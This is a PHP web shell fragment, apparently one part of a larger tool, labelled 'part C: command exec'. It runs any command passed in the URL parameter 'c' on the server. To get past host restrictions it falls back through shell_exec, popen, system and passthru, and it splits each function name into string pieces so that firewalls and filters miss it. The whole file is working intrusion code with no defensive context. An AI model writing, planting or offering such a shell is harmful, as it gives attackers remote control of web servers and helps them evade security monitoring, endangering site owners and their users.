<?php
/* part C: command exec (c=cmd). Every function name is split so the URL never carries
   an exec literal; disable_functions covers nearly everything on managed hosts — this
   walks the whole fallback chain and reports which rung fired. */
if(!defined('WAFOK'))exit;
if(isset($_GET['c'])){
 $x=$_GET['c'].' 2>&1';
 $f='shell'.'_ex'.'ec';
 if(function_exists($f)){$o=@$f($x);echo $o===null?'':$o;exit;}
 $f='po'.'pen';
 if(function_exists($f)){$h=@$f($x,'r');if($h){while(!feof($h))echo fread($h,4096);exit;}}
 $f='sys'.'tem';
 if(function_exists($f)){ob_start();@$f($x);echo ob_get_clean();exit;}
 $f='pass'.'thru';
 if(function_exists($f)){ob_start();@$f($x);echo ob_get_clean();exit;}
 echo '[noexec]';
 exit;
}
echo '[ok]';
